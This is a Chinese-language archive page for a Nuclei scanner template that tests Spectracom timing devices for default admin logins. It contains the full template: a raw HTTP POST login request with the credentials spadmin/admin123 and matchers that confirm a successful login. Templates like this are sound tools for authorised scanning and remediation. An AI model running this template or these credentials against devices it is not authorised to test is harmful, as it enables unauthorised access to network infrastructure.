---
title: 'spectracom-default-login: Spectracom Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: spectracom-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/spectracom/spectracom-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Ei1P98cKHzcQumDXK0fA6_-jlAQSZ0zfxY70CTvssULltc4fO-eH6yv5ssVVfHENAKCS0R7tPsAJUY5R
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/spectracom/spectracom-default-login.yaml
- https://safran-navigation-timing.com/wp-content/uploads/2023/02/SecureSync-QuickStart-Guide-PN1200-5000-0051Rev12.pdf
- https://www.manualslib.com/manual/1279178/Spectracom-Securesync.html?page=231
- https://safran-navigation-timing.com/wp-content/uploads/2021/07/SecureSync2400-Get-Started-Guide-PN2400-5000-0051Rev5.pdf
- https://febo.com/pipermail/time-nuts_lists.febo.com/2023-January/107261.html
- https://safran-navigation-timing.com/wp-content/uploads/2021/07/NetClock-9483-NENA-075-001-Security-Compliance-Report_TN18-101_B-1.pdf
- https://www.ka-comminc.com/pdf/NetClock-Instruction_Manual.pdf
- https://safran-navigation-timing.com/online-manuals/NC/Content/NC_and_SS/Com/Topics/APPENDIX/CLICommands.htm
- https://www.manualslib.com/manual/2834195/Spectracom-9183.html?page=44
---

# spectracom-default-login: Spectracom Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ei1P98cKHzcQumDXK0fA6_-jlAQSZ0zfxY70CTvssULltc4fO-eH6yv5ssVVfHENAKCS0R7tPsAJUY5R) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：spectracom-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Spectracom default admin credentials were discovered.

## PoC

```yaml
id: spectracom-default-login

info:
  name: Spectracom Default Login
  author: madrobot
  severity: high
  description: Spectracom default admin credentials were discovered.
  reference:
    - https://orolia.com/manuals/NC/Content/NC_and_SS/Com/Topics/ADMIN/Passwords.htm
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: spectracom,default-login,vuln

http:
  - raw:
      - |
        POST /users/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        data%5Bbutton%5D=submit&data%5BUser%5D%5Busername%5D={{username}}&data%5BUser%5D%5Bpassword%5D={{password}}

    payloads:
      username:
        - spadmin
      password:
        - admin123
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "spectracom"
          - "deleted"
        part: header
        condition: and

      - type: status
        status:
          - 302
# digest: 4b0a00483046022100f0360657d52d58d58e07a5317155e802e64b3dc9f22b4a53ca2e24526aa00642022100a02c5370515b1417e911899a602ced7926c843bf012891db2a439920964d5d1b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_spectracom-default-login-spectracom-default-login.yaml`](../../pocs/2025/2025_spectracom-default-login-spectracom-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/spectracom/spectracom-default-login.yaml
- https://safran-navigation-timing.com/wp-content/uploads/2023/02/SecureSync-QuickStart-Guide-PN1200-5000-0051Rev12.pdf
- https://www.manualslib.com/manual/1279178/Spectracom-Securesync.html?page=231
- https://safran-navigation-timing.com/wp-content/uploads/2021/07/SecureSync2400-Get-Started-Guide-PN2400-5000-0051Rev5.pdf
- https://febo.com/pipermail/time-nuts_lists.febo.com/2023-January/107261.html
- https://safran-navigation-timing.com/wp-content/uploads/2021/07/NetClock-9483-NENA-075-001-Security-Compliance-Report_TN18-101_B-1.pdf
- https://www.ka-comminc.com/pdf/NetClock-Instruction_Manual.pdf
- https://safran-navigation-timing.com/online-manuals/NC/Content/NC_and_SS/Com/Topics/APPENDIX/CLICommands.htm
- https://www.manualslib.com/manual/2834195/Spectracom-9183.html?page=44
